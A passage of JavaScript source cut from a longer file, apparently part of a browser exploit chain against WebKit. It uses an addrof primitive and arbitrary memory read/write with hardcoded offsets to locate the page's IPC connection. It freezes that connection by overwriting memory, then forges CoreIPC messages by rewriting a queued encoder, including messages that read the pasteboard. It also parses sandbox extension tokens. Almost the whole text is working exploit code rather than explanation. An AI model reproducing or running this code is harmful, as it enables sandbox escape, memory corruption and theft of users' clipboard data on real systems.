      e.string(url); e.string(srcURL);
      var head = e.bytes(), t = bytesOf(tail), p = bytesOf(pad);
      var aligned = alignUpVal(head.length, 8);
      var out = new Uint8Array(aligned + (t ? t.length : 0));
      out.set(head, 0);
      var plen = aligned - head.length;
      if (p) for (var i = 0; i < plen && i < p.length; i++)
        out[head.length + i] = p[i];
      if (t) out.set(t, aligned);
      return out;
    },
    /* Pasteboard sync reads: SyncRequestID u64 at body+0x10 before args,
     * destination 0, optional<PageIdentifier> disengaged by default. */
    pasteboardChangeCount: function (S, name) {
      var e = new Enc(); e.header(0x11b3, 0); e.u64(S);
      e.string(name == null ? "general" : String(name)); e.bool(false);
      return e.bytes();
    },
    pasteboardStringForType: function (S, type, name) {
      var e = new Enc(); e.header(0x11b7, 0); e.u64(S);
      e.string(name == null ? "general" : String(name));
      e.string(type == null ? "public.plain-text" : String(type));
      e.bool(false); return e.bytes();
    },
    pasteboardReadBuffer: function (S, index, type, name) {
      var e = new Enc(); e.header(0x11bc, 0); e.u64(S);
      if (index == null) e.bool(false);
      else { e.bool(true); e.u64(index); }
      e.string(type == null ? "public.utf8-plain-text" : String(type));
      e.string(name == null ? "general" : String(name));
      e.bool(false); return e.bytes();
    },
    pasteboardAllItemInfo: function (S, changeCount, name, pageID) {
      var e = new Enc(); e.header(0x11ae, 0); e.u64(S);
      e.string(name == null ? "general" : String(name));
      e.u64(changeCount == null ? 0n : changeCount);
      if (pageID == null) e.bool(false);
      else { e.bool(true); e.u64(pageID); }
      return e.bytes();
    },
    pasteboardTypes: function (S, name) {
      var e = new Enc(); e.header(0x11b9, 0); e.u64(S);
      e.string(name == null ? "general" : String(name)); e.bool(false);
      return e.bytes();
    }
  };

  function parseSandboxToken(tok) {
    try {
      if (typeof tok !== "string")
        return { ok: false, e: "type" };
      if (tok.length < 65 || tok.charAt(64) !== ";")
        return { ok: false, e: "format" };
      var mac = tok.slice(0, 64);
      if (!/^[0-9a-fA-F]{64}$/.test(mac))
        return { ok: false, e: "mac" };
      var rest = tok.slice(65);
      var parts = [], start = 0, i;
      for (i = 0; i < 10; i++) {
        var idx = rest.indexOf(";", start);
        if (idx < 0) return { ok: false, e: "fields", got: parts.length };
        parts.push(rest.slice(start, idx));
        start = idx + 1;
      }
      parts.push(rest.slice(start));
      var h = function (s) {
        if (!/^[0-9a-fA-F]+$/.test(s)) return null;
        try { return BigInt("0x" + s); } catch (e) { return null; }
      };
      var type = h(parts[0]), flags = h(parts[1]), uid = h(parts[2]),
          gid = h(parts[3]), classLen = h(parts[4]);
      var cls = parts[5];
      var t0 = h(parts[6]), t1 = h(parts[7]), t2 = h(parts[8]),
          storage = h(parts[9]);
      var path = parts[10];
      if (type === null || flags === null || uid === null || gid === null ||
          classLen === null || t0 === null || t1 === null || t2 === null ||
          storage === null)
        return { ok: false, e: "hex" };
      if (BigInt(cls.length) !== classLen)
        return { ok: false, e: "classlen", want: hx(classLen), got: cls.length };
      return {
        ok: true, mac: mac.toLowerCase(),
        type: Number(type), flags: Number(flags), uid: Number(uid),
        gid: Number(gid), classLen: Number(classLen), className: cls,
        targets: [hx(t0), hx(t1), hx(t2)], storageClass: Number(storage),
        path: path, rawLength: tok.length
      };
    } catch (e) {
      return { ok: false, e: "throw", m: String(e && e.message || e) };
    }
  }

  function makeCoreIPC(win, b2api) {
    function fail(e, extra) {
      var o = { ok: false, e: e };
      if (extra) for (var k in extra) if (extra[k] !== undefined) o[k] = extra[k];
      return o;
    }
    function readQ(env, mem, a) {
      return readQAny(env, mem, a);
    }
    function readPtr(env, mem, a) {
      var v = readQ(env, mem, a);
      if (v == null) return null;
      var p = normPtr(v);
      return isAddr(p) ? p : null;
    }
    function netWake(opts) {
      opts = opts || {};
      var out = { ok: false, method: null, ret: null, type: null, err: "" };
      if (typeof opts.wake === "function") {
        try {
          var r0 = opts.wake();
          out.ok = true; out.method = "custom";
          out.ret = (typeof r0 === "bigint") ? hx(r0) : r0;
          out.type = typeof r0; return out;
        } catch (e0) { out.err = String(e0 && e0.message || e0); }
      }
      var origin = "";
      try { origin = (win.location && win.location.origin) ? win.location.origin : ""; } catch (eL) {}
      var url = opts.netWakeUrl || (origin + "/netwake?ncCoreIpc=1&t=" + Date.now());
      if (typeof win.XMLHttpRequest === "function") {
        try {
          var x = new win.XMLHttpRequest();
          x.open("GET", url, false);
          x.send();
          out.ok = true; out.method = "syncXHR(0x10fe)";
          out.ret = x.status; out.type = typeof x.status; return out;
        } catch (e1) {
          out.err += "syncXHR:" + String(e1 && e1.message || e1).slice(0, 80);
        }
      }
      try {
        if (win.document) {
          var ck = win.document.cookie;
          out.ok = true; out.method = "document.cookie(0x10f9)";
          out.ret = ck; out.type = typeof ck; return out;
        }
      } catch (e2) {
        out.err += (out.err ? "; " : "") + "cookie:" +
                   String(e2 && e2.message || e2).slice(0, 80);
      }
      return out;
    }
    function wake(opts) {
      opts = opts || {};
      if (opts.connection === "net" || opts.connection === "Net")
        return netWake(opts);
      var out = { ok: false, method: null, ret: null, type: null, err: "" };
      var doc = null;
      try { doc = win.document; } catch (e) {}
      if (!doc) { out.err = "no-document"; return out; }
      if (typeof opts.wake === "function") {
        try {
          var r0 = opts.wake();
          out.ok = true; out.method = "custom";
          out.ret = (typeof r0 === "bigint") ? hx(r0) : r0;
          out.type = typeof r0; return out;
        } catch (e0) { out.err = String(e0 && e0.message || e0); }
      }
      var attempts = [];
      if (typeof doc.queryCommandEnabled === "function") {
        attempts.push(["queryCommandEnabled(undo)", function () {
          return doc.queryCommandEnabled("undo");
        }]);
      }
      if (typeof doc.execCommand === "function") {
        attempts.push(["execCommand(undo)", function () {
          return doc.execCommand("undo");
        }]);
      }
      try {
        if (win.speechSynthesis && typeof win.speechSynthesis.getVoices === "function") {
          attempts.push(["speechSynthesis.getVoices", function () {
            return win.speechSynthesis.getVoices();
          }]);
        }
      } catch (eS) {}
      for (var i = 0; i < attempts.length; i++) {
        try {
          var r = attempts[i][1]();
          out.ok = true; out.method = attempts[i][0];
          out.ret = (typeof r === "bigint") ? hx(r) : r;
          out.type = typeof r;
          return out;
        } catch (e1) {
          out.err += (out.err ? "; " : "") + attempts[i][0] + ":" +
                     String(e1 && e1.message || e1).slice(0, 80);
        }
      }
      return out;
    }
    function gates() {
      try {
        var env = makeEnv(win);
        if (env.e) return fail(env.e, env);
        var g = coreGates(env);
        if (g.mem) delete g.mem;
        return g;
      } catch (e) {
        return fail("throw", { m: String(e && e.message || e).slice(0, 120) });
      }
    }
    function anchorWith(env, mem) {
      try {
        if (typeof win.addrof !== "function") return { e: "no-addrof" };
        if (!win.document) return { e: "no-document" };
        var da = null;
        try { da = BigInt(env.A(win.document)); } catch (e) { da = null; }
        if (da === null) return { e: "nodocaddr" };
        var doc = null, docOff = null;
        var doffs = [0x18, 0x10, 0x20, 0x08];
        for (var di = 0; di < doffs.length; di++) {
          var dv = readQ(env, mem, da + BigInt(doffs[di]));
          if (dv != null) {
            var dvm = dv & MASK39;
            if (isAddr(dvm)) { doc = dvm; docOff = doffs[di]; break; }
          }
        }
        if (!doc) return { e: "nodoc" };
        var A1 = readPtr(env, mem, doc + 0x280n);
        var frame = A1 ? readPtr(env, mem, A1 + 8n) : null;
        var Cframe = frame ? readPtr(env, mem, frame + 0x18n) : null;
        var page = Cframe ? readPtr(env, mem, Cframe + 8n) : null;
        if (!A1 || !frame || !Cframe || !page)
          return { e: "anchor", doc: hx(doc), A1: hx(A1), frame: hx(frame),
                   Cframe: hx(Cframe), page: hx(page) };
        var pageC8 = readQ(env, mem, page + 0xc8n);
        var pageID = readQ(env, mem, page + 0x28n);
        var frameID = readQ(env, mem, frame + 0x20n);
        var chrome = readPtr(env, mem, page + 0x48n);
        var cc = chrome ? readPtr(env, mem, chrome + 0x10n) : null;
        var impl = cc ? readPtr(env, mem, cc + 0x10n) : null;
        var wpBaseRaw = impl ? readQ(env, mem, impl + 8n) : null;
        var wpBase = normPtr(wpBaseRaw);
        var webPage = isAddr(wpBase) ? (wpBase - 0x10n) : null;
        var wp30 = webPage ? readQ(env, mem, webPage + 0x30n) : null;
        var wp38 = webPage ? readQ(env, mem, webPage + 0x38n) : null;
        var wp = readPtr(env, mem, 0x1e49e7610n + env.S);
        var conn = wp ? readPtr(env, mem, wp + 0x28n) : null;
        if (!wp || !conn || pageID == null || frameID == null)
          return { e: "anchor2", wp: hx(wp), conn: hx(conn),
                   pageID: hx(pageID), frameID: hx(frameID) };
        var connClient = readQ(env, mem, conn + 8n);
        var res = {
          ok: true, S: hx(env.S), doc: hx(doc), docOff: docOff,
          A1: hx(A1), frame: hx(frame), Cframe: hx(Cframe), page: hx(page),
          pageC8EqFrame: pageC8 != null && normPtr(pageC8) === frame,
          pageID: hx(pageID), frameID: hx(frameID),
          webPage: hx(webPage), wp38EqPage: wp38 != null && normPtr(wp38) === page,
          wp30EqPageID: wp30 === pageID, wp: hx(wp), conn: hx(conn),
          clientEqWp: connClient != null && normPtr(connClient) === wp
        };
        if (!res.pageC8EqFrame || !res.wp30EqPageID || !res.wp38EqPage ||
            !res.clientEqWp || !webPage)
          return { e: "anchorcheck", detail: res };
        res._doc = doc; res._frame = frame; res._page = page;
        res._webPage = webPage; res._wp = wp; res._conn = conn;
        res._pageID = pageID; res._frameID = frameID;
        return res;
      } catch (e) {
        return { e: "throw", m: String(e && e.message || e).slice(0, 120) };
      }
    }
    function snapConn(mem, conn, errOut) {
      var r = mem.readBytes(conn, 0x198);
      if (!r.ok) {
        if (errOut) {
          errOut.e = r.e; if (r.xe != null) errOut.xe = r.xe;
          if (r.i != null) errOut.i = r.i;
          if (r.detail) errOut.detail = r.detail;
        }
        return null;
      }
      var b = r.bytes;
      return {
        raw: b,
        valid: b[0x21], connected: b[0x48],
        pad49: hexOf(b.slice(0x49, 0x50)),
        q40: u64le(b, 0x40),
        c4c: u32le(b, 0x4c), c54: u32le(b, 0x54), c58: u32le(b, 0x58),
        lock: b[0xb8],
        pending: u64le(b, 0x160),
        port: u64le(b, 0x140) & 0xffffffffn,
        src: u64le(b, 0x148),
        start: u64le(b, 0xc0), end: u64le(b, 0xc8),
        mask: u64le(b, 0xd0), buf: u64le(b, 0xd8),
        cap: u64le(b, 0xe0) & 0xffffffffn
      };
    }
    function idleCheck(s) {
      if (!s) return "read";
      if (s.valid !== 1) return "valid=" + s.valid;
      if (s.connected !== 1) return "connected=" + s.connected;
      if (s.c58 !== 0) return "c58=" + s.c58;
      if (s.c54 !== 0) return "c54=" + s.c54;
      if (s.c4c !== 0) return "c4c=" + s.c4c;
      if (s.lock !== 0) return "lock=" + s.lock;
      if (s.pending !== 0n) return "pending=" + hx(s.pending);
      if (s.q40 === 0n) return "q40=0";
      if (s.port === 0n || s.port === 0xffffffffn) return "port=" + hx(s.port);
      if (s.src === 0n) return "src=0";
      if (s.cap === 0n || (s.cap & (s.cap - 1n)) !== 0n)
        return "cap=" + hx(s.cap);
      if (s.mask !== s.cap - 1n) return "mask=" + hx(s.mask);
      if (s.start !== s.end)
        return "notidle=" + hx(s.start) + "/" + hx(s.end);
      if (s.buf === 0n || (s.buf & 7n) !== 0n) return "buf=" + hx(s.buf);
      return "";
    }
    function brief(s) {
      if (!s) return null;
      return {
        valid: s.valid, conn: s.connected, pad49: s.pad49, q40: hx(s.q40),
        c4c: s.c4c, c54: s.c54, c58: s.c58, lock: s.lock,
        pend: hx(s.pending), port: hx(s.port), src: hx(s.src),
        start: hx(s.start), end: hx(s.end), mask: hx(s.mask),
        buf: hx(s.buf), cap: hx(s.cap)
      };
    }
    function netAnchorWith(env, mem) {
      try {
        var wp = readPtr(env, mem, 0x1e49e7610n + env.S);
        if (!wp) return { e: "no-wp" };
        var netObj = readPtr(env, mem, wp + 0x150n);
        var netConn = netObj ? readPtr(env, mem, netObj + 0x18n) : null;
        if (!netObj || !netConn)
          return { e: "anchor-net", wp: hx(wp), netObj: hx(netObj),
                   netConn: hx(netConn) };
        var s = snapConn(mem, netConn);
        var res = {
          ok: true, connection: "net", wp: hx(wp), netObj: hx(netObj),
          conn: hx(netConn), connState: brief(s)
        };
        res._wp = wp; res._netObj = netObj; res._conn = netConn; res._s = s;
        return res;
      } catch (e) {
        return { e: "throw", m: String(e && e.message || e).slice(0, 120) };
      }
    }
    function anchor() {
      try {
        var env = makeEnv(win);
        if (env.e) return fail(env.e, env);
        var g = coreGates(env);
        if (!g.ok) return fail("gate", { gates: g.gates, why: g.why });
        var a = anchorWith(env, g.mem);
        if (a.e) return fail(a.e, a);
        var connErr = {};
        var s = snapConn(g.mem, a._conn, connErr);
        if (!s) return fail("conn-read", { conn: hx(a._conn), connErr: connErr });
        var out = {};
        for (var k in a) if (k.charAt(0) !== "_") out[k] = a[k];
        out.connState = brief(s);
        return out;
      } catch (e) {
        return fail("throw", { m: String(e && e.message || e).slice(0, 120) });
      }
    }
    function netAnchor() {
      try {
        var env = makeEnv(win);
        if (env.e) return fail(env.e, env);
        var g = coreGates(env);
        if (!g.ok) return fail("gate", { gates: g.gates, why: g.why });
        var a = netAnchorWith(env, g.mem);
        if (a.e) return fail(a.e, a);
        var connErr = {};
        var s = snapConn(g.mem, a._conn, connErr);
        if (!s) return fail("conn-read", { conn: hx(a._conn), connErr: connErr });
        var out = {};
        for (var k in a) if (k.charAt(0) !== "_") out[k] = a[k];
        out.connState = brief(s);
        return out;
      } catch (e) {
        return fail("throw", { m: String(e && e.message || e).slice(0, 120) });
      }
    }
    function send(msg, destOrOpts, bodyOrOpts, maybeOpts) {
      var opts = null;
      if (typeof msg === "string" || typeof msg === "number") {
        if (bodyOrOpts instanceof Uint8Array || Array.isArray(bodyOrOpts) ||
            (typeof bodyOrOpts === "string" && /^0x/.test(bodyOrOpts)))
          opts = maybeOpts || {};
        else opts = bodyOrOpts || {};
      } else if (msg && typeof msg === "object") {
        opts = destOrOpts || {};
      }
      var maxRetries = 2;
      if (opts && opts.retries != null) {
        var rn = Number(opts.retries);
        if (rn >= 0 && rn <= 5) maxRetries = Math.floor(rn);
      }
      if (opts && opts.noRetry) maxRetries = 0;
      var attempts = 0, r = null;
      for (var a = 0; a <= maxRetries; a++) {
        attempts++;
        r = sendOnce(msg, destOrOpts, bodyOrOpts, maybeOpts);
        if (!r || r.ok !== false || r.e !== "still-frozen" ||
            r.note === "STAY_FROZEN_NO_WAKE" ||
            (r.wake && r.wake.ok === false))
          break;
      }
      if (r && typeof r === "object") r.sendAttempts = attempts;
      return r;
    }
    function sendOnce(msg, destOrOpts, bodyOrOpts, maybeOpts) {
      var frozen = null;
      try {
        var name = null, dest = null, body = null, opts = {};
        if (typeof msg === "string" || typeof msg === "number") {
          name = Number(msg);
          dest = destOrOpts;
          if (bodyOrOpts instanceof Uint8Array || Array.isArray(bodyOrOpts) ||
              (typeof bodyOrOpts === "string" && /^0x/.test(bodyOrOpts))) {
            body = bytesOf(bodyOrOpts);
            opts = maybeOpts || {};
          } else {
            opts = bodyOrOpts || {};
          }
        } else if (msg && typeof msg === "object") {
          opts = destOrOpts || {};
          if (msg.body != null) {
            body = bytesOf(msg.body);
            name = msg.name != null ? Number(msg.name) : null;
            dest = msg.dest != null ? msg.dest : null;
          } else if (msg.payload != null) {
            name = msg.name != null ? Number(msg.name) : null;
            dest = msg.dest != null ? msg.dest : null;
            if (name === null || !(name >= 0 && name <= 0xffff))
              return fail("name");
            var pbytes = bytesOf(msg.payload);
            if (!pbytes) return fail("payload");
            var fl = msg.flags == null ? 0 : Number(msg.flags);
            if (!(fl >= 0 && fl <= 0x0f)) return fail("flags");
            var d64 = coerceU64(dest);
            if (d64 === null) return fail("dest");
            body = concatBytes(buildHeader(name, d64, fl), pbytes);
            dest = d64;
          } else {
            return fail("body");
          }
        } else {
          return fail("message");
        }
        if (!body || body.length < 16) return fail("body-len");
        if (body.length > 0x1000) return fail("body-too-big",
          { len: body.length, note: "inline/OOL candidate capacity is 0x1000" });
        var bName = u16le(body, 2), bDest = u64le(body, 8);
        if (name === null) name = bName;
        if (dest === null) dest = bDest;
        var destB = coerceU64(dest);
        if (destB === null) return fail("dest");
        if (!(name >= 0 && name <= 0xffff)) return fail("name");
        if (bName !== name || bDest !== destB)
          return fail("header-mismatch",
            { name: hx(name), bodyName: hx(bName),
              dest: hx(destB), bodyDest: hx(bDest) });
        if (body[0] > 0x0f) return fail("flags", { flags: body[0] });
        var isNet = (opts.connection === "net" || opts.connection === "Net");
        if (isNet && opts.connection !== "net") {
          var oNet = {};
          for (var okk in opts) oNet[okk] = opts[okk];
          oNet.connection = "net"; opts = oNet;
        }
        var env = makeEnv(win);
        if (env.e) return fail(env.e, env);
        var g = coreGates(env);
        if (!g.ok) return fail("gate", { gates: g.gates, why: g.why });
        var mem = g.mem;
        var a = isNet ? netAnchorWith(env, mem) : anchorWith(env, mem);
        if (a.e) return fail("anchor", a);
        var conn = a._conn;
        var pageID = isNet ? null : a._pageID;
        var frameID = isNet ? null : a._frameID;
        var candDest = isNet ? 0n : pageID;
        var need = body.length, paddedLen = round4(need);
        var bodyHex = hexOf(body);
        var baseOut = {
          name: hx(name), dest: hx(destB), bodyLen: need,
          paddedLen: paddedLen, bodyHex: bodyHex,
          message: { name: hx(name), dest: hx(destB), bodyLen: need },
          frameID: hx(frameID), pageID: hx(pageID),
          connection: isNet ? "net" : "parent",
          anchor: { conn: hx(conn), webPage: isNet ? null : hx(a._webPage),
                    netObj: isNet ? hx(a._netObj) : null }
        };
        if (opts.dry) {
          baseOut.ok = true; baseOut.dry = true;
          baseOut.gates = { invoke: true, da: true, memset: true,
                            memmove: true, webkit: true };
          return baseOut;
        }
        var preWake = null;
        if (opts.preWake !== false) {
          preWake = wake(opts);
          if (!preWake.ok) return fail("wake-pre", { wake: preWake });
        }
        var s0 = snapConn(mem, conn);
        var idle0 = idleCheck(s0);
        if (idle0) return fail("idle", { err: idle0, conn: brief(s0) });
        var freeze = mem.setBytes(conn + 0x48n, 0, 1);
        if (!freeze.ok) return fail("freeze-write", { write: freeze });
        frozen = { mem: mem, conn: conn, s0: s0, opts: opts };
        var sf = snapConn(mem, conn);
        if (!sf || sf.connected !== 0 || sf.valid !== 1 ||
            sf.pad49 !== s0.pad49 || sf.q40 !== s0.q40 || sf.c4c !== 0 ||
            sf.lock !== 0 || sf.pending !== 0n || sf.start !== sf.end) {
          var fix0 = mem.setBytes(conn + 0x48n, s0.connected, 1);
          if (!fix0.ok)
            return fail("freeze-verify", { conn: brief(sf), fix: fix0,
              note: "STAY_FROZEN_NO_WAKE" });
          frozen = null;
          return fail("freeze-verify", { conn: brief(sf), fix: fix0 });
        }
        if (typeof opts.afterFreeze === "function")
          opts.afterFreeze({ mem: mem, conn: conn, s0: s0, anchor: a });
        var trig = [];
        function triggerOnce(label, fn) {
          try {
            fn();
            trig.push(label);
          } catch (e) { trig.push(label + "Err"); }
          var ss = snapConn(mem, conn);
          if (!ss) return { s: null, depth: -1 };
          var depth = Number((ss.end - ss.start) & ss.mask);
          return { s: ss, depth: depth };
        }
        var tRes = { s: null, depth: -1 };
        if (typeof opts.trigger === "function") {
          tRes = triggerOnce("custom", opts.trigger);
        }
        if (tRes.depth <= 0 && isNet) {
          var origin = "";
          try { origin = (win.location && win.location.origin) ? win.location.origin : ""; } catch (eO) {}
          var netUrl = opts.netTriggerUrl ||
            (origin + "/netq?ncCoreIpc=1&t=" + Date.now());
          if (typeof win.fetch === "function") {
            tRes = triggerOnce("fetch", function () {
              var pr = win.fetch(netUrl, { cache: "no-store" });
              if (pr && typeof pr.catch === "function") pr.catch(function () {});
            });
          }
          if (tRes.depth <= 0 && typeof win.XMLHttpRequest === "function") {
            tRes = triggerOnce("xhr", function () {
              var nx = new win.XMLHttpRequest();
              nx.open("GET", netUrl + "&xhr=1", true);
              nx.send();
            });
          }
          if (tRes.depth <= 0 && win.navigator &&
              typeof win.navigator.sendBeacon === "function") {
            tRes = triggerOnce("sendBeacon", function () {
              win.navigator.sendBeacon(netUrl + "&sb=1", "ncCoreIpc");
            });
          }
        }
        if (tRes.depth <= 0 && !isNet) {
          var hist = win.history;
          if (hist && typeof hist.replaceState === "function") {
            tRes = triggerOnce("replaceState", function () {
              hist.replaceState({ ncCoreIpc: 1 }, win.document.title);
            });
          }
        }
        if (tRes.depth <= 0 && !isNet && win.history &&
            typeof win.history.pushState === "function") {
          tRes = triggerOnce("pushState", function () {
            win.history.pushState({ ncCoreIpc: 2 }, win.document.title);
          });
        }
        if (tRes.depth <= 0 && !isNet && win.console &&
            typeof win.console.log === "function") {
          tRes = triggerOnce("console.log", function () {
            win.console.log("ncCoreIpc-trigger");
          });
        }
        var st = tRes.s;
        if (!st || st.connected !== 0 || st.valid !== 1 || st.lock !== 0 ||
            st.pending !== 0n || st.q40 !== s0.q40 ||
            st.pad49 !== s0.pad49 || tRes.depth <= 0) {
          var fix1 = mem.setBytes(conn + 0x48n, s0.connected, 1);
          if (!fix1.ok)
            return fail("trigger", { trig: trig, depth: tRes.depth,
              conn: brief(st), fix: fix1, note: "STAY_FROZEN_NO_WAKE" });
          frozen = null;
          var wk1 = wake(opts);
          return fail("trigger", { trig: trig, depth: tRes.depth,
            conn: brief(st), fix: fix1, wake: wk1 });
        }
        var depth = tRes.depth;
        var scanN = Math.min(depth, 64);
        var cands = [], names = [];
        function readQa(a) { return readQ(env, mem, a); }
        function encMeta(ptr) {
          var q0 = readQa(ptr), destq = readQa(ptr + 8n),
              ool = readQa(ptr + 0x10n), oolcap = readQa(ptr + 0x18n),
              size = readQa(ptr + 0x220n), attbuf = readQa(ptr + 0x228n),
              attcc = readQa(ptr + 0x230n);
          if (q0 == null || destq == null || ool == null || oolcap == null ||
              size == null || attbuf == null || attcc == null) return null;
          var nm = Number(q0 & 0xffffn);
          var oolPtr = ool === 0n ? 0n : normPtr(ool);
          var oolCap = normPtr(oolcap);
          if (ool !== 0n && (!isAddr(oolPtr) || oolCap === 0n ||
              oolCap > 0x100000n)) return null;
          var bodyBase = (ool === 0n) ? (ptr + 0x20n) : oolPtr;
          var bodyCap = (ool === 0n) ? 0x200n : oolCap;
          var attCnt = Number((attcc >> 32n) & 0xffffffffn);
          var attCap = attcc & 0xffffffffn;
          var bh = mem.readBytes(bodyBase, 16);
          if (!bh.ok) return null;
          return {
            name: nm, dest: destq, oolRaw: ool, oolPtr: oolPtr,
            oolCap: oolCap, size: size, attBuf: normPtr(attbuf),
            attCap: attCap, attCnt: attCnt, bodyBase: bodyBase,
            bodyCap: bodyCap, bodyName: u16le(bh.bytes, 2),
            bodyDest: u64le(bh.bytes, 8), bodyFlags: bh.bytes[0],
            bodyHeaderHex: hexOf(bh.bytes)
          };
        }
        for (var i = 0; i < scanN; i++) {
          var idx = (st.start + BigInt(i)) & st.mask;
          var ptr = readQa(st.buf + idx * 8n);
          if (ptr == null) { names.push("null"); continue; }
          var p = normPtr(ptr);
          if (!isAddr(p)) { names.push("bad"); continue; }
          var m = encMeta(p);
          if (!m) { names.push("metaerr"); continue; }
          names.push(hx(m.name) + "/" + hx(m.dest));
          if (m.dest === candDest && m.attCnt === 0 && m.attCap === 0n &&
              m.attBuf === 0n && m.bodyCap >= BigInt(paddedLen) &&
              m.bodyName === m.name && m.bodyDest === m.dest &&
              m.size >= 16n && m.size <= m.bodyCap) {
            cands.push({ slot: i, idx: idx, enc: p, meta: m });
          }
        }
        var pick = null;
        for (var cj = cands.length - 1; cj >= 0; cj--) {
          if (cands[cj].meta.name === 0xbb4) { pick = cands[cj]; break; }
        }
        if (!pick && cands.length) {
          pick = cands[0];
          for (var ck = 1; ck < cands.length; ck++)
            if (cands[ck].meta.bodyCap >= pick.meta.bodyCap) pick = cands[ck];
        }
        if (!pick) {
          var fix2 = mem.setBytes(conn + 0x48n, s0.connected, 1);
          if (!fix2.ok) {
            var sp2f = snapConn(mem, conn);
            return fail("candidate", { trig: trig, depth: depth, names: names,
              fix: fix2, note: "STAY_FROZEN_NO_WAKE",
              postErr: idleCheck(sp2f), conn: brief(sp2f), base: baseOut });
          }
          frozen = null;
          var wk2 = wake(opts);
          var sp2 = snapConn(mem, conn);
          return fail("candidate", { trig: trig, depth: depth, names: names,
            fix: fix2, wake: wk2, postErr: idleCheck(sp2),
            conn: brief(sp2), base: baseOut });
        }
        var enc = pick.enc, m = pick.meta;
        var candInfo = {
          trig: trig, depth: depth, names: names, slot: pick.slot,
          enc: hx(enc), origName: hx(m.name), origDest: hx(m.dest),
          origSize: hx(m.size), ool: hx(m.oolRaw),
          bodyBase: hx(m.bodyBase), bodyCap: hx(m.bodyCap),
          attCnt: m.attCnt, bodyHeader: m.bodyHeaderHex
        };
        var encSnap = mem.readBytes(enc, 0x238);
        if (!encSnap.ok) {
          var fix3 = mem.setBytes(conn + 0x48n, s0.connected, 1);
          if (!fix3.ok)
            return fail("encsnap", { detail: encSnap, fix: fix3,
              note: "STAY_FROZEN_NO_WAKE" });
          frozen = null;
          var wk3 = wake(opts);
          return fail("encsnap", { detail: encSnap, fix: fix3, wake: wk3 });
        }
        var es = encSnap.bytes;
        if (u16le(es, 0) !== m.name || u64le(es, 8) !== m.dest ||
            u64le(es, 0x220) !== m.size || u32le(es, 0x234) !== 0) {
          var fix4 = mem.setBytes(conn + 0x48n, s0.connected, 1);
          if (!fix4.ok)
            return fail("encsnap-verify", { fix: fix4,
              note: "STAY_FROZEN_NO_WAKE" });
          frozen = null;
          var wk4 = wake(opts);
          return fail("encsnap-verify", { fix: fix4, wake: wk4 });
        }
        var maxLen = Number(m.size) > paddedLen ? Number(m.size) : paddedLen;
        var snapLen = Number(m.bodyCap < BigInt(maxLen) ? m.bodyCap : BigInt(maxLen));
        if (snapLen < 16) snapLen = 16;
        var bodySnap = mem.readBytes(m.bodyBase, snapLen);
        if (!bodySnap.ok) {
          var fix5 = mem.setBytes(conn + 0x48n, s0.connected, 1);
          if (!fix5.ok)
            return fail("bodysnap", { detail: bodySnap, fix: fix5,
              note: "STAY_FROZEN_NO_WAKE" });
          frozen = null;
          var wk5 = wake(opts);
          return fail("bodysnap", { detail: bodySnap, fix: fix5, wake: wk5 });
        }
        var bsnap = bodySnap.bytes;
        var sc = snapConn(mem, conn);
        var slotPtr = sc ? readQa(sc.buf + pick.idx * 8n) : null;
        if (!sc || sc.connected !== 0 || sc.valid !== 1 || sc.lock !== 0 ||
            sc.pending !== 0n || sc.c4c !== 0 || sc.q40 !== s0.q40 ||
            sc.pad49 !== s0.pad49 || sc.start !== st.start ||
            sc.end !== st.end || slotPtr == null ||
            normPtr(slotPtr) !== enc) {
          var fix6 = mem.setBytes(conn + 0x48n, s0.connected, 1);
          if (!fix6.ok)
            return fail("still-frozen", { conn: brief(sc), fix: fix6,
              note: "STAY_FROZEN_NO_WAKE" });
          frozen = null;
          var wk6 = wake(opts);
          return fail("still-frozen", { conn: brief(sc), fix: fix6, wake: wk6 });
        }
        var padded = new Uint8Array(paddedLen);
        for (var pb = 0; pb < need; pb++) padded[pb] = body[pb];
        var hdr16 = new Uint8Array(16);
        for (var hi = 0; hi < 16; hi++) hdr16[hi] = es[hi];
        hdr16[0] = name & 0xff;
        hdr16[1] = (name >> 8) & 0xff;
        var db = le64(destB);
        for (var dbi = 0; dbi < 8; dbi++) hdr16[8 + dbi] = db[dbi];
        var sizeBytes = le64(need);
        function rollback(why, extra) {
          var a1 = mem.writeBytes(m.bodyBase, bsnap);
          var a2 = mem.writeBytes(enc, es.slice(0, 16));
          var a3 = mem.writeBytes(enc + 0x220n, le64(m.size));
          var enc2 = mem.readBytes(enc, 0x238);
          var body2 = mem.readBytes(m.bodyBase, snapLen);
          var okR = enc2.ok && body2.ok &&
            u16le(enc2.bytes, 0) === m.name &&
            u64le(enc2.bytes, 8) === m.dest &&
            u64le(enc2.bytes, 0x220) === m.size &&
            hexOf(body2.bytes) === hexOf(bsnap);
          var r48 = mem.setBytes(conn + 0x48n, s0.connected, 1);
          var o = fail(why, extra);
          o.base = baseOut;
          o.candidate = candInfo;
          if (!r48.ok) {
            var spf = snapConn(mem, conn);
            o.note = "STAY_FROZEN_NO_WAKE";
            o.rollback = { writes: [a1, a2, a3], ok: okR, r48: r48,
                           note: "STAY_FROZEN_NO_WAKE", wake: null,
                           postErr: idleCheck(spf), conn: brief(spf) };
            return o;
          }
          frozen = null;
          var wk = wake(opts);
          var sp = snapConn(mem, conn);
          o.rollback = { writes: [a1, a2, a3], ok: okR, r48: r48,
                         wake: wk, postErr: idleCheck(sp),
                         conn: brief(sp) };
          return o;
        }
        var w1 = mem.writeBytes(m.bodyBase, padded);
        if (!w1.ok) return rollback("wbody", w1);
        var w2 = mem.writeBytes(enc, hdr16);
        if (!w2.ok) return rollback("whdr", w2);
        var w3 = mem.writeBytes(enc + 0x220n, sizeBytes);
        if (!w3.ok) return rollback("wsize", w3);
        var enc2 = mem.readBytes(enc, 0x238);
        var body2 = mem.readBytes(m.bodyBase, paddedLen);
        var rbOk = enc2.ok && body2.ok &&
          u16le(enc2.bytes, 0) === name &&
          u64le(enc2.bytes, 8) === destB &&
          u64le(enc2.bytes, 0x220) === BigInt(need) &&
          u64le(enc2.bytes, 0x10) === m.oolRaw &&
          u64le(enc2.bytes, 0x18) === m.oolCap &&
          u64le(enc2.bytes, 0x228) === m.attBuf &&
          u32le(enc2.bytes, 0x234) === 0 &&
          hexOf(enc2.bytes.slice(2, 8)) === hexOf(es.slice(2, 8)) &&
          hexOf(body2.bytes) === hexOf(padded);
        if (!rbOk) {
          return rollback("readback", {
            encName: enc2.ok ? hx(u16le(enc2.bytes, 0)) : null,
            encDest: enc2.ok ? hx(u64le(enc2.bytes, 8)) : null,
            encSize: enc2.ok ? hx(u64le(enc2.bytes, 0x220)) : null,
            bodyWant: hexOf(padded),
            bodyGot: body2.ok ? hexOf(body2.bytes) : null
          });
        }
